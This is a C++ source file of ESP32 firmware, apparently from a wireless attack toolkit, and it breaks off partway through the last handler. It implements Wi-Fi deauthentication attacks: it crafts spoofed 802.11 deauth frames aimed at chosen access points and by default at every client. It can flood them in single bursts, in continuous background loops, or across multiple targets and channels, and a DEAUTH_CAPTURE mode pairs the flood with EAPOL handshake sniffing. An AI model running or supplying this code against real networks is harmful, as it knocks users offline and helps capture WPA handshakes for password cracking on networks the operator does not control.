#include "commands/deauth_commands.h"

#include <Arduino.h>
#include <ArduinoJson.h>
#include <esp_wifi.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>

#include <algorithm>
#include <cstdio>
#include <cstring>

#include "DeauthMultiRules.h"
#include "DeauthRules.h"
#include "NrDebugLog.h"
#include "app/AppContext.h"
#include "core/mac_utils.h"
#include "core/regulatory.h"
#include "core/wifi_band.h"
#include "core/wifi_channels.h"
#include "deauth_detector.h"
#include "protocol/Response.h"
#include "sniffer.h"

namespace {

static BridgeProtocol* gDeauthProto = nullptr;

struct DeauthTxStats {
    uint32_t requested = 0;
    uint32_t sent = 0;
    uint32_t failed = 0;
    uint32_t elapsedMs = 0;
};

static float framesPerSecond(uint32_t frames, uint32_t elapsedMs) {
    if (elapsedMs == 0) return 0.0f;
    return (static_cast<float>(frames) * 1000.0f) / static_cast<float>(elapsedMs);
}

static DeauthTxStats transmitDeauthFrames(
    const uint8_t bssid[6],
    const uint8_t client[6],
    uint32_t count,
    uint16_t intervalMs,
    uint8_t reason
) {
    DeauthTxStats stats;
    stats.requested = count;
    const uint32_t startedMs = millis();

    uint8_t deauthFrame[26] = {
        0xC0, 0x00, 0x00, 0x00,
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x07
    };
    memcpy(deauthFrame + 4, client, 6);
    memcpy(deauthFrame + 10, bssid, 6);
    memcpy(deauthFrame + 16, bssid, 6);

    uint16_t seq = 0x0010;
    for (uint32_t i = 0; i < count; i++) {
        deauthFrame[22] = seq & 0xFF;
        deauthFrame[23] = (seq >> 8) & 0xFF;
        deauthFrame[25] = reason;
        if (esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, sizeof(deauthFrame), true) == ESP_OK) {
            stats.sent++;
        } else {
            stats.failed++;
        }
        seq += 0x0010;
        if (intervalMs > 0 && i + 1 < count) delay(intervalMs);
    }
    stats.elapsedMs = millis() - startedMs;
    return stats;
}

static volatile bool gDeauthLoopActive = false;
static volatile bool gDeauthLoopStopRequested = false;
static TaskHandle_t gDeauthLoopTaskHandle = nullptr;
static uint8_t gDeauthLoopBssid[6] = {0};
static uint8_t gDeauthLoopClient[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
static uint32_t gDeauthLoopDurationSec = 0;
static uint16_t gDeauthLoopIntervalMs = 100;
static uint8_t gDeauthLoopReason = 7;
static uint32_t gDeauthLoopSent = 0;
static uint32_t gDeauthLoopFailed = 0;
static uint32_t gDeauthLoopStartedMs = 0;

static void sendDeauthLoopStatsEvent(const char* status, bool stopped) {
    JsonDocument ev;
    ev["status"] = status;
    ev["mode"] = "loop";
    ev["sent_frames"] = gDeauthLoopSent;
    ev["failed_frames"] = gDeauthLoopFailed;
    ev["duration_s"] = gDeauthLoopDurationSec;
    ev["interval_ms"] = gDeauthLoopIntervalMs;
    const uint32_t elapsedMs =
        gDeauthLoopStartedMs == 0 ? 0 : (millis() - gDeauthLoopStartedMs);
    ev["elapsed_ms"] = elapsedMs;
    ev["pps"] = framesPerSecond(gDeauthLoopSent, elapsedMs);
    ev["stopped"] = stopped;
    gDeauthProto->sendEvent("deauth_stats", ev);
}

static void deauthLoopTaskFn(void*) {
    uint8_t frame[26] = {
        0xC0, 0x00, 0x00, 0x00,
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x07
    };
    memcpy(frame + 4, gDeauthLoopClient, 6);
    memcpy(frame + 10, gDeauthLoopBssid, 6);
    memcpy(frame + 16, gDeauthLoopBssid, 6);

    const uint32_t durationMs = gDeauthLoopDurationSec * 1000UL;
    uint16_t seq = 0x0010;
    uint32_t lastStatsMs = millis();

    while (!gDeauthLoopStopRequested) {
        const uint32_t elapsedMs = millis() - gDeauthLoopStartedMs;
        if (durationMs > 0 && elapsedMs >= durationMs) break;

        frame[22] = seq & 0xFF;
        frame[23] = (seq >> 8) & 0xFF;
        frame[25] = gDeauthLoopReason;
        if (esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), true) == ESP_OK) {
            gDeauthLoopSent++;
        } else {
            gDeauthLoopFailed++;
        }
        seq += 0x0010;

        if (millis() - lastStatsMs >= 2000) {
            lastStatsMs = millis();
            sendDeauthLoopStatsEvent("running", false);
        }

        uint32_t sleepMs = gDeauthLoopIntervalMs;
        if (durationMs > 0) {
            const uint32_t remainingMs = durationMs > elapsedMs
                ? durationMs - elapsedMs
                : 0;
            if (remainingMs < sleepMs) sleepMs = remainingMs;
        }
        if (sleepMs > 0) vTaskDelay(pdMS_TO_TICKS(sleepMs));
        else vTaskDelay(pdMS_TO_TICKS(1));
    }

    gDeauthLoopActive = false;
    sendDeauthLoopStatsEvent("finished", gDeauthLoopStopRequested);
    gDeauthLoopTaskHandle = nullptr;
    vTaskDelete(nullptr);
}

static void stopDeauthLoopAndWait(uint32_t timeoutMs = 1200) {
    if (!gDeauthLoopActive && gDeauthLoopTaskHandle == nullptr) return;
    gDeauthLoopStopRequested = true;
    const uint32_t started = millis();
    while (gDeauthLoopActive && millis() - started < timeoutMs) {
        delay(10);
    }
    if (!gDeauthLoopActive) gDeauthLoopTaskHandle = nullptr;
}

// ── DEAUTH_MULTI ──────────────────────────────────────────────────────────────
struct DeauthMultiTarget {
    uint8_t bssid[6] = {};
    uint8_t channel = 0;
    uint32_t requested = 0;
    uint32_t sent = 0;
    uint32_t failed = 0;
};

static DeauthMultiTarget gDeauthMultiTargets[deauth_multi::kMaxTargets] = {};
static size_t gDeauthMultiTargetCount = 0;
static uint8_t gDeauthMultiClient[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
static uint32_t gDeauthMultiCountPerTarget = 1;
static uint32_t gDeauthMultiDurationSec = 0;
static uint16_t gDeauthMultiIntervalMs = deauth_multi::kDefaultIntervalMs;
static uint8_t gDeauthMultiReason = 7;
static volatile bool gDeauthMultiActive = false;
static volatile bool gDeauthMultiStopRequested = false;
static TaskHandle_t gDeauthMultiTaskHandle = nullptr;
static uint32_t gDeauthMultiStartedMs = 0;
static uint32_t gDeauthMultiSent = 0;
static uint32_t gDeauthMultiFailed = 0;
static uint8_t gDeauthMultiCurrentChannel = 0;
static char gDeauthMultiCurrentBssid[18] = {0};

static void formatDeauthMultiMac(const uint8_t mac[6], char out[18]) {
    snprintf(
        out,
        18,
        "%02X:%02X:%02X:%02X:%02X:%02X",
        mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]
    );
}

static bool prepareDeauthMultiChannel(uint8_t channel, String& error) {
    if (!wifi_channels::isValidChannel(channel)) {
        error = "invalid channel";
        return false;
    }
    if (!regulatory::validateChannel(channel, error)) {
        return false;
    }

    const char* band = channel <= 14 ? "2g" : "5g";
    WifiBandMode bandMode = WifiBandMode::BAND_2G;
    String bandError;
    if (!wifi_band::configure(band, bandMode, bandError)) {
        error = bandError;
        return false;
    }

    esp_err_t setupErr = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    if (setupErr != ESP_OK) {
        error = "channel set failed: ";
        error += esp_err_to_name(setupErr);
        return false;
    }

    wifi_config_t apCfg = {};
    setupErr = esp_wifi_get_config(WIFI_IF_AP, &apCfg);
    if (setupErr == ESP_OK) {
        apCfg.ap.channel = channel;
        setupErr = esp_wifi_set_config(WIFI_IF_AP, &apCfg);
    }
    if (setupErr == ESP_OK) {
        setupErr = esp_wifi_start();
    }
    if (setupErr != ESP_OK && setupErr != ESP_ERR_WIFI_STATE) {
        error = "WiFi setup failed: ";
        error += esp_err_to_name(setupErr);
        return false;
    }
    delay(20);
    return true;
}

static bool sendDeauthMultiFrame(
    const DeauthMultiTarget& target,
    uint16_t sequence,
    uint8_t reason
) {
    uint8_t frame[26] = {
        0xC0, 0x00, 0x00, 0x00,
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x07
    };
    memcpy(frame + 4, gDeauthMultiClient, 6);
    memcpy(frame + 10, target.bssid, 6);
    memcpy(frame + 16, target.bssid, 6);
    frame[22] = sequence & 0xFF;
    frame[23] = (sequence >> 8) & 0xFF;
    frame[25] = reason;
    return esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), true) == ESP_OK;
}

static uint32_t deauthMultiRequestedTotal() {
    uint32_t total = 0;
    for (size_t i = 0; i < gDeauthMultiTargetCount; ++i) {
        total += gDeauthMultiTargets[i].requested;
    }
    return total;
}

static void appendDeauthMultiTargets(JsonDocument& doc) {
    JsonArray targets = doc["targets"].to<JsonArray>();
    for (size_t i = 0; i < gDeauthMultiTargetCount; ++i) {
        const DeauthMultiTarget& target = gDeauthMultiTargets[i];
        char bssid[18];
        formatDeauthMultiMac(target.bssid, bssid);
        JsonObject entry = targets.add<JsonObject>();
        entry["bssid"] = bssid;
        entry["channel"] = target.channel;
        entry["requested_frames"] = target.requested;
        entry["sent_frames"] = target.sent;
        entry["failed_frames"] = target.failed;
    }
}

static void sendDeauthMultiStatsEvent(const char* status, bool stopped) {
    JsonDocument ev;
    ev["status"] = status;
    ev["mode"] = "multi";
    ev["target_count"] = gDeauthMultiTargetCount;
    ev["requested_frames"] = deauthMultiRequestedTotal();
    ev["sent_frames"] = gDeauthMultiSent;
    ev["failed_frames"] = gDeauthMultiFailed;
    ev["duration_s"] = gDeauthMultiDurationSec;
    ev["interval_ms"] = gDeauthMultiIntervalMs;
    ev["channel"] = gDeauthMultiCurrentChannel;
    if (gDeauthMultiCurrentBssid[0] != '\0') {
        ev["target_bssid"] = gDeauthMultiCurrentBssid;
    }
    const uint32_t elapsedMs =
        gDeauthMultiStartedMs == 0 ? 0 : (millis() - gDeauthMultiStartedMs);
    ev["elapsed_ms"] = elapsedMs;
    ev["pps"] = framesPerSecond(gDeauthMultiSent, elapsedMs);
    ev["stopped"] = stopped;
    appendDeauthMultiTargets(ev);
    gDeauthProto->sendEvent("deauth_stats", ev);
}

static void deauthMultiTaskFn(void*) {
    const uint32_t durationMs = gDeauthMultiDurationSec * 1000UL;
    uint16_t sequence = 0x0010;
    uint32_t lastStatsMs = millis();

    while (!gDeauthMultiStopRequested) {
        const uint32_t cycleElapsedMs = millis() - gDeauthMultiStartedMs;
        if (durationMs > 0 && cycleElapsedMs >= durationMs) break;

        for (size_t targetIndex = 0;
             targetIndex < gDeauthMultiTargetCount && !gDeauthMultiStopRequested;
             ++targetIndex) {
            DeauthMultiTarget& target = gDeauthMultiTargets[targetIndex];
            gDeauthMultiCurrentChannel = target.channel;
            formatDeauthMultiMac(target.bssid, gDeauthMultiCurrentBssid);

            String channelError;
            if (!prepareDeauthMultiChannel(target.channel, channelError)) {
                const uint32_t attempted = gDeauthMultiCountPerTarget;
                target.requested += attempted;
                target.failed += attempted;
                gDeauthMultiFailed += attempted;
                NRSUITE_DEBUG_PRINTF(
                    "DEAUTH_MULTI: target %s channel %u setup failed: %s\n",
                    gDeauthMultiCurrentBssid,
                    target.channel,
                    channelError.c_str()
                );
                continue;
            }

            for (uint32_t frameIndex = 0;
                 frameIndex < gDeauthMultiCountPerTarget && !gDeauthMultiStopRequested;
                 ++frameIndex) {
                const uint32_t elapsedMs = millis() - gDeauthMultiStartedMs;
                if (durationMs > 0 && elapsedMs >= durationMs) break;

                target.requested++;
                if (sendDeauthMultiFrame(target, sequence, gDeauthMultiReason)) {
                    target.sent++;
                    gDeauthMultiSent++;
                } else {
                    target.failed++;
                    gDeauthMultiFailed++;
                }
                sequence += 0x0010;

                if (millis() - lastStatsMs >= 2000) {
                    lastStatsMs = millis();
                    sendDeauthMultiStatsEvent("running", false);
                }

                if (frameIndex + 1 < gDeauthMultiCountPerTarget) {
                    uint32_t sleepMs = gDeauthMultiIntervalMs;
                    if (durationMs > 0) {
                        const uint32_t nowElapsedMs = millis() - gDeauthMultiStartedMs;
                        const uint32_t remainingMs = durationMs > nowElapsedMs
                            ? durationMs - nowElapsedMs
                            : 0;
                        if (remainingMs < sleepMs) sleepMs = remainingMs;
                    }
                    if (sleepMs > 0) vTaskDelay(pdMS_TO_TICKS(sleepMs));
                    else vTaskDelay(pdMS_TO_TICKS(1));
                }
            }
        }

        if (gDeauthMultiStopRequested) break;
        if (durationMs > 0 && millis() - gDeauthMultiStartedMs >= durationMs) break;
        vTaskDelay(pdMS_TO_TICKS(1));
    }

    gDeauthMultiActive = false;
    sendDeauthMultiStatsEvent("finished", gDeauthMultiStopRequested);
    gDeauthMultiTaskHandle = nullptr;
    vTaskDelete(nullptr);
}

static void stopDeauthMultiLoopAndWait(uint32_t timeoutMs = 1500) {
    if (!gDeauthMultiActive && gDeauthMultiTaskHandle == nullptr) return;
    gDeauthMultiStopRequested = true;
    const uint32_t started = millis();
    while (gDeauthMultiActive && millis() - started < timeoutMs) {
        delay(10);
    }
    if (!gDeauthMultiActive) gDeauthMultiTaskHandle = nullptr;
}

static void runDeauthMultiBurst() {
    gDeauthMultiStartedMs = millis();
    gDeauthMultiSent = 0;
    gDeauthMultiFailed = 0;
    gDeauthMultiCurrentChannel = 0;
    gDeauthMultiCurrentBssid[0] = '\0';
    for (size_t i = 0; i < gDeauthMultiTargetCount; ++i) {
        gDeauthMultiTargets[i].requested = 0;
        gDeauthMultiTargets[i].sent = 0;
        gDeauthMultiTargets[i].failed = 0;
    }

    uint16_t sequence = 0x0010;
    for (size_t targetIndex = 0; targetIndex < gDeauthMultiTargetCount; ++targetIndex) {
        DeauthMultiTarget& target = gDeauthMultiTargets[targetIndex];
        gDeauthMultiCurrentChannel = target.channel;
        formatDeauthMultiMac(target.bssid, gDeauthMultiCurrentBssid);

        String channelError;
        if (!prepareDeauthMultiChannel(target.channel, channelError)) {
            target.requested += gDeauthMultiCountPerTarget;
            target.failed += gDeauthMultiCountPerTarget;
            gDeauthMultiFailed += gDeauthMultiCountPerTarget;
            NRSUITE_DEBUG_PRINTF(
                "DEAUTH_MULTI: target %s channel %u setup failed: %s\n",
                gDeauthMultiCurrentBssid,
                target.channel,
                channelError.c_str()
            );
            continue;
        }

        for (uint32_t frameIndex = 0; frameIndex < gDeauthMultiCountPerTarget; ++frameIndex) {
            target.requested++;
            if (sendDeauthMultiFrame(target, sequence, gDeauthMultiReason)) {
                target.sent++;
                gDeauthMultiSent++;
            } else {
                target.failed++;
                gDeauthMultiFailed++;
            }
            sequence += 0x0010;
            if (frameIndex + 1 < gDeauthMultiCountPerTarget && gDeauthMultiIntervalMs > 0) {
                delay(gDeauthMultiIntervalMs);
            }
        }
    }
    sendDeauthMultiStatsEvent("finished", false);
}


bool deauthRuntimeActive() {
    return gDeauthLoopActive || gDeauthLoopTaskHandle != nullptr ||
           gDeauthMultiActive || gDeauthMultiTaskHandle != nullptr;
}

}  // namespace

bool handleDeauthMultiCommand(uint8_t id, JsonDocument& doc, CommandContext& context) {
    const char* cmd = doc["cmd"] | "";
    (void)cmd;
    gDeauthProto = &context.proto;

        JsonVariant args = doc["args"];
        JsonArray targets = args["targets"].as<JsonArray>();
        if (targets.isNull() || targets.size() == 0) {
            gDeauthProto->sendResp(id, false, "targets required");
            return true;
        }
        if (targets.size() > deauth_multi::kMaxTargets) {
            gDeauthProto->sendResp(id, false, "too many targets");
            return true;
        }

        const char* clientStr = args["client"] | "FF:FF:FF:FF:FF:FF";
        uint8_t client[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
        if (!mac_utils::parse(clientStr, client)) {
            gDeauthProto->sendResp(id, false, "invalid client");
            return true;
        }

        gDeauthMultiTargetCount = 0;
        for (JsonVariant targetVar : targets) {
            const char* bssidStr = targetVar["bssid"] | "";
            uint8_t channel = targetVar["channel"].as<uint8_t>();
            uint8_t bssid[6] = {0};
            if (!mac_utils::parse(bssidStr, bssid)) {
                gDeauthProto->sendResp(id, false, "invalid target bssid");
                return true;
            }
            if (!wifi_channels::isValidChannel(channel)) {
                gDeauthProto->sendResp(id, false, "invalid target channel");
                return true;
            }
            String regulatoryError;
            if (!regulatory::validateChannel(channel, regulatoryError)) {
                gDeauthProto->sendResp(id, false, regulatoryError.c_str());
                return true;
            }
            bool duplicate = false;
            for (size_t existing = 0; existing < gDeauthMultiTargetCount; ++existing) {
                if (memcmp(gDeauthMultiTargets[existing].bssid, bssid, 6) == 0) {
                    duplicate = true;
                    break;
                }
            }
            if (duplicate) {
                gDeauthProto->sendResp(id, false, "duplicate target bssid");
                return true;
            }
            DeauthMultiTarget& target = gDeauthMultiTargets[gDeauthMultiTargetCount++];
            target = DeauthMultiTarget{};
            memcpy(target.bssid, bssid, 6);
            target.channel = channel;
        }

        const char* modeStr = args["mode"] | "burst";
        const bool loopMode = strcmp(modeStr, "loop") == 0;
        if (!loopMode && strcmp(modeStr, "burst") != 0) {
            gDeauthProto->sendResp(id, false, "invalid mode");
            return true;
        }

        uint32_t count = args["count"].as<uint32_t>();
        if (count == 0) count = 20;
        count = deauth_multi::clampFrameCount(count);
        uint32_t durationSec = args["duration"].as<uint32_t>();
        durationSec = deauth_multi::clampDurationSec(durationSec);
        uint16_t intervalMs = deauth_multi::kDefaultIntervalMs;
        if (args["interval_ms"].is<uint16_t>()) {
            intervalMs = args["interval_ms"].as<uint16_t>();
        } else if (args["deauth_interval_ms"].is<uint16_t>()) {
            intervalMs = args["deauth_interval_ms"].as<uint16_t>();
        }
        intervalMs = deauth_multi::clampIntervalMs(intervalMs);
        uint8_t reason = args["reason"].is<uint8_t>() ? args["reason"].as<uint8_t>() : 7;

        context.radioIdle();

        memcpy(gDeauthMultiClient, client, 6);
        gDeauthMultiCountPerTarget = count;
        gDeauthMultiDurationSec = durationSec;
        gDeauthMultiIntervalMs = intervalMs;
        gDeauthMultiReason = reason;

        if (loopMode) {
            gDeauthMultiSent = 0;
            gDeauthMultiFailed = 0;
            gDeauthMultiStartedMs = millis();
            gDeauthMultiCurrentChannel = 0;
            gDeauthMultiCurrentBssid[0] = '\0';
            gDeauthMultiStopRequested = false;
            gDeauthMultiActive = true;
            for (size_t i = 0; i < gDeauthMultiTargetCount; ++i) {
                gDeauthMultiTargets[i].requested = 0;
                gDeauthMultiTargets[i].sent = 0;
                gDeauthMultiTargets[i].failed = 0;
            }

            BaseType_t created = xTaskCreate(
                deauthMultiTaskFn,
                "deauthMulti",
                4096,
                nullptr,
                1,
                &gDeauthMultiTaskHandle
            );
            if (created != pdPASS) {
                gDeauthMultiActive = false;
                gDeauthMultiTaskHandle = nullptr;
                gDeauthProto->sendResp(id, false, "failed to start deauth multi task");
                return true;
            }

            JsonDocument resp;
            resp["ok"] = true;
            resp["mode"] = "multi";
            resp["active"] = true;
            resp["target_count"] = gDeauthMultiTargetCount;
            resp["count"] = gDeauthMultiCountPerTarget;
            resp["duration"] = gDeauthMultiDurationSec;
            resp["interval_ms"] = gDeauthMultiIntervalMs;
            resp["requested_frames"] = 0;
            resp["sent_frames"] = 0;
            resp["failed_frames"] = 0;
            resp["elapsed_ms"] = 0;
            resp["pps"] = 0.0f;
            appendDeauthMultiTargets(resp);
            String json;
            serializeJson(resp, json);
            gDeauthProto->sendRaw(TYPE_RESP, id, (const uint8_t*)json.c_str(), json.length());
            return true;
        }

        runDeauthMultiBurst();
        const uint32_t elapsedMs = millis() - gDeauthMultiStartedMs;
        JsonDocument resp;
        resp["ok"] = true;
        resp["mode"] = "multi";
        resp["active"] = false;
        resp["target_count"] = gDeauthMultiTargetCount;
        resp["count"] = gDeauthMultiCountPerTarget;
        resp["duration"] = gDeauthMultiDurationSec;
        resp["interval_ms"] = gDeauthMultiIntervalMs;
        resp["requested_frames"] = deauthMultiRequestedTotal();
        resp["sent_frames"] = gDeauthMultiSent;
        resp["failed_frames"] = gDeauthMultiFailed;
        resp["elapsed_ms"] = elapsedMs;
        resp["pps"] = framesPerSecond(gDeauthMultiSent, elapsedMs);
        appendDeauthMultiTargets(resp);
        String json;
        serializeJson(resp, json);
        gDeauthProto->sendRaw(TYPE_RESP, id, (const uint8_t*)json.c_str(), json.length());
    
    return true;
}

bool handleDeauthBurstCommand(uint8_t id, JsonDocument& doc, CommandContext& context) {
    const char* cmd = doc["cmd"] | "";
    (void)cmd;
    gDeauthProto = &context.proto;

        JsonVariant args = doc["args"];
        const char* band = args["band"] | "auto";
        WifiBandMode bandMode = WifiBandMode::BAND_2G;
        String bandError;
        if (!wifi_band::configure(band, bandMode, bandError)) {
            gDeauthProto->sendResp(id, false, bandError.c_str());
            return true;
        }

        uint8_t channel = args["channel"].as<uint8_t>() ? args["channel"].as<uint8_t>() : 1;
        if (!wifi_channels::isValidChannel(channel)) {
            gDeauthProto->sendResp(id, false, "invalid channel");
            return true;
        }
        String regulatoryError;
        if (!regulatory::validateChannel(channel, regulatoryError)) {
            gDeauthProto->sendResp(id, false, regulatoryError.c_str());
            return true;
        }

        uint32_t count = args["count"].as<uint32_t>() ? args["count"].as<uint32_t>() : 1;
        count = constrain(count, 1U, 200U);
        uint16_t intervalMs = args["deauth_interval_ms"].as<uint16_t>() ?
            args["deauth_interval_ms"].as<uint16_t>() : 50;
        intervalMs = constrain(intervalMs, 10, 10000);
        uint8_t reason = args["reason"].as<uint8_t>() ? args["reason"].as<uint8_t>() : 7;

        const char* bssidStr = args["bssid"] | "";
        const char* clientStr = args["client"] | "FF:FF:FF:FF:FF:FF";
        uint8_t bssid[6] = {0};
        uint8_t client[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
        if (!mac_utils::parse(bssidStr, bssid)) {
            gDeauthProto->sendResp(id, false, "invalid bssid");
            return true;
        }
        if (!mac_utils::parse(clientStr, client)) {
            gDeauthProto->sendResp(id, false, "invalid client");
            return true;
        }

        esp_err_t setupErr = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
        if (setupErr != ESP_OK) {
            String msg = "channel set failed: ";
            msg += esp_err_to_name(setupErr);
            gDeauthProto->sendResp(id, false, msg.c_str());
            return true;
        }
        wifi_config_t apCfg = {};
        setupErr = esp_wifi_get_config(WIFI_IF_AP, &apCfg);
        if (setupErr == ESP_OK) {
            apCfg.ap.channel = channel;
            setupErr = esp_wifi_set_config(WIFI_IF_AP, &apCfg);
        }
        if (setupErr == ESP_OK) {
            setupErr = esp_wifi_start();
        }
        if (setupErr != ESP_OK && setupErr != ESP_ERR_WIFI_STATE) {
            String msg = "WiFi setup failed: ";
            msg += esp_err_to_name(setupErr);
            gDeauthProto->sendResp(id, false, msg.c_str());
            return true;
        }
        delay(20);

        DeauthTxStats stats = transmitDeauthFrames(
            bssid, client, count, intervalMs, reason
        );

        JsonDocument resp;
        resp["ok"] = true;
        resp["mode"] = "burst";
        resp["channel"] = channel;
        resp["requested_frames"] = stats.requested;
        resp["sent_frames"] = stats.sent;
        resp["failed_frames"] = stats.failed;
        resp["interval_ms"] = intervalMs;
        resp["elapsed_ms"] = stats.elapsedMs;
        resp["pps"] = framesPerSecond(stats.sent, stats.elapsedMs);
        String json;
        serializeJson(resp, json);
        gDeauthProto->sendRaw(TYPE_RESP, id, (const uint8_t*)json.c_str(), json.length());
    
    return true;
}

bool handleDeauthStopCommand(uint8_t id, JsonDocument& doc, CommandContext& context) {
    const char* cmd = doc["cmd"] | "";
    (void)cmd;
    gDeauthProto = &context.proto;

        const bool multiWasActive =
            gDeauthMultiActive || gDeauthMultiTaskHandle != nullptr;
        const uint32_t sent = multiWasActive ? gDeauthMultiSent : gDeauthLoopSent;
        const uint32_t failed = multiWasActive ? gDeauthMultiFailed : gDeauthLoopFailed;
        const uint32_t startedMs = multiWasActive
            ? gDeauthMultiStartedMs
            : gDeauthLoopStartedMs;
        const uint32_t elapsedMs = startedMs == 0 ? 0 : (millis() - startedMs);
        stopDeauthLoopAndWait();
        stopDeauthMultiLoopAndWait();
        JsonDocument resp;
        resp["ok"] = true;
        resp["mode"] = multiWasActive ? "multi" : "loop";
        resp["sent_frames"] = sent;
        resp["failed_frames"] = failed;
        resp["elapsed_ms"] = elapsedMs;
        resp["pps"] = framesPerSecond(sent, elapsedMs);
        if (multiWasActive) {
            resp["target_count"] = gDeauthMultiTargetCount;
            appendDeauthMultiTargets(resp);
        }
        String json;
        serializeJson(resp, json);
        gDeauthProto->sendRaw(TYPE_RESP, id, (const uint8_t*)json.c_str(), json.length());
    
    return true;
}

bool handleDeauthCommand(uint8_t id, JsonDocument& doc, CommandContext& context) {
    const char* cmd = doc["cmd"] | "";
    (void)cmd;
    gDeauthProto = &context.proto;

        JsonVariant args = doc["args"];

        const char* band = args["band"] | "auto";
        WifiBandMode bandMode = WifiBandMode::BAND_2G;
        String bandError;
        if (!wifi_band::configure(band, bandMode, bandError)) {
            gDeauthProto->sendResp(id, false, bandError.c_str());
            return true;
        }

        uint8_t channel = args["channel"].as<uint8_t>() ? args["channel"].as<uint8_t>() : 1;
        if (!wifi_channels::isValidChannel(channel)) {
            gDeauthProto->sendResp(id, false, "invalid channel");
            return true;
        }
        String regulatoryError;
        if (!regulatory::validateChannel(channel, regulatoryError)) {
            gDeauthProto->sendResp(id, false, regulatoryError.c_str());
            return true;
        }

        const char* mode = args["mode"] | "burst";
        const bool loopMode = strcmp(mode, "loop") == 0 && strcmp(cmd, "DEAUTH") == 0;
        uint32_t count = args["count"].as<uint32_t>() ? args["count"].as<uint32_t>() : 150;
        count = constrain(count, 1U, 2000U);
        uint32_t durationSec = deauth_rules::resolveDurationSec(
            args["duration"].is<uint32_t>(),
            args["duration"].as<uint32_t>()
        );
        durationSec = deauth_rules::clampDurationSec(durationSec);
        uint8_t reason = args["reason"].as<uint8_t>() ? args["reason"].as<uint8_t>() : 7;
        uint16_t intervalMs = args["deauth_interval_ms"].as<uint16_t>() ?
            args["deauth_interval_ms"].as<uint16_t>() : 100;
        intervalMs = constrain(intervalMs, 10, 10000);

        const char* bssidStr = args["bssid"] | "";
        const char* clientStr = args["client"] | "FF:FF:FF:FF:FF:FF";
        uint8_t bssid[6] = {0};
        uint8_t client[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
        if (!mac_utils::parse(bssidStr, bssid)) {
            gDeauthProto->sendResp(id, false, "invalid bssid");
            return true;
        }
        if (!mac_utils::parse(clientStr, client)) {
            gDeauthProto->sendResp(id, false, "invalid client");
            return true;
        }

        context.radioIdle();
        esp_err_t setupErr = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
        if (setupErr != ESP_OK) {
            String msg = "channel set failed: ";
            msg += esp_err_to_name(setupErr);
            gDeauthProto->sendResp(id, false, msg.c_str());
            return true;
        }

        wifi_config_t apCfg = {};
        setupErr = esp_wifi_get_config(WIFI_IF_AP, &apCfg);
        if (setupErr == ESP_OK) {
            apCfg.ap.channel = channel;
            setupErr = esp_wifi_set_config(WIFI_IF_AP, &apCfg);
        }
        if (setupErr == ESP_OK) {
            setupErr = esp_wifi_start();
        }
        if (setupErr != ESP_OK && setupErr != ESP_ERR_WIFI_STATE) {
            String msg = "WiFi setup failed: ";
            msg += esp_err_to_name(setupErr);
            gDeauthProto->sendResp(id, false, msg.c_str());
            return true;
        }
        delay(250);

        if (loopMode) {
            gDeauthLoopSent = 0;
            gDeauthLoopFailed = 0;
            gDeauthLoopDurationSec = durationSec;
            gDeauthLoopIntervalMs = intervalMs;
            gDeauthLoopReason = reason;
            memcpy(gDeauthLoopBssid, bssid, 6);
            memcpy(gDeauthLoopClient, client, 6);
            gDeauthLoopStartedMs = millis();
            gDeauthLoopStopRequested = false;
            gDeauthLoopActive = true;

            BaseType_t created = xTaskCreate(
                deauthLoopTaskFn,
                "deauthLoop",
                4096,
                nullptr,
                1,
                &gDeauthLoopTaskHandle
            );
            if (created != pdPASS) {
                gDeauthLoopActive = false;
                gDeauthLoopTaskHandle = nullptr;
                gDeauthProto->sendResp(id, false, "failed to start deauth loop task");
                return true;
            }

            JsonDocument resp;
            resp["ok"] = true;
            resp["mode"] = "loop";
            resp["active"] = true;
            resp["channel"] = channel;
            resp["duration"] = durationSec;
            resp["interval_ms"] = intervalMs;
            String json;
            serializeJson(resp, json);
            gDeauthProto->sendRaw(TYPE_RESP, id, (const uint8_t*)json.c_str(), json.length());
            return true;
        }

        DeauthTxStats stats = transmitDeauthFrames(
            bssid, client, count, intervalMs, reason
        );

        if (strcmp(cmd, "DEAUTH_CAPTURE") == 0) {
            context.sniffer.setEapolFilter(true, bssid);
            context.sniffer.startFixed(channel, bandMode != WifiBandMode::BAND_2G);
        }

        JsonDocument statsDoc;
        statsDoc["status"] = "finished";
        statsDoc["mode"] = "burst";
        statsDoc["bssid"] = bssidStr;
        statsDoc["client"] = clientStr;
        statsDoc["channel"] = (int)channel;
        statsDoc["count"] = count;
        statsDoc["requested_frames"] = stats.requested;
        statsDoc["sent_frames"] = stats.sent;
        statsDoc["failed_frames"] = stats.failed;
        statsDoc["interval_ms"] = intervalMs;
        statsDoc["elapsed_ms"] = stats.elapsedMs;
        statsDoc["pps"] = framesPerSecond(stats.sent, stats.elapsedMs);
        statsDoc["reason"] = reason;
        gDeauthProto->sendEvent("deauth_stats", statsDoc);

        JsonDocument resp;
        resp["ok"] = true;
        resp["mode"] = "burst";
        resp["channel"] = channel;
        resp["requested_frames"] = stats.requested;
        resp["sent_frames"] = stats.sent;
        resp["failed_frames"] = stats.failed;
        resp["interval_ms"] = intervalMs;
        resp["elapsed_ms"] = stats.elapsedMs;
